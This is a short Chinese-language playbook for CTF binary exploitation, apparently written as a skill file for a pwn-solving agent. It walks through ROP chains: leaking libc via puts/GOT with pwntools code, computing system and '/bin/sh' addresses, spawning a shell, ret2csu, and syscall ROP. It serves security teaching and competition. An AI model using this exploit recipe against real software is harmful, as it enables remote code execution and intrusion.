---
name: rop-ret2libc
when: 需要 ROP 链 / 泄露 libc / ret2libc / ret2csu / syscall ROP
tags: pwn, rop, ret2libc, libc
---
# ROP / ret2libc

1. **准备**：`pwn_info(vuln)` 或 `<recon>` 取保护/PLT/GOT；`gadgets(filter="pop rdi")` 找 `pop rdi; ret`（同理 rsi/rdx/ret/leave/syscall）；libc 偏移已在 `<recon>`。
2. **泄露 libc（两阶段）**：
```python
elf = ELF('./vuln'); libc = ELF('./libc.so.6')
p.sendline(flat(b'A'*off, pop_rdi, elf.got['puts'], elf.plt['puts'], elf.symbols['main']))
leak = u64(p.recvuntil(b'\n', drop=True).ljust(8, b'\0'))
base = leak - libc.symbols['puts']
system = base + libc.symbols['system']
binsh = base + next(libc.search(b'/bin/sh'))
```
3. **二阶段**：`flat(b'A'*off, ret, pop_rdi, binsh, system)`；`ret` 用来 16 字节栈对齐（否则 movaps 崩）。
4. **无 pop rdi**：用 ret2csu（`__libc_csu_init` 两个 gadget 控 rdi/rsi/rdx 调任意函数）。
5. **纯 syscall**：`syscall; ret` + `pop rax/rdi/rsi/rdx`；x86_64 号：read=0 write=1 open=2 mprotect=10 execve=59（x86: 3/4/5/11）。寄存器不够可先 read 到 .bss 再跳。
6. **坑**：puts 泄露是 6 字节+`\n`，务必 `ljust(8,b'\0')`；PIE 先泄露返回地址算 base；远程打不通先本地同脚本验证。
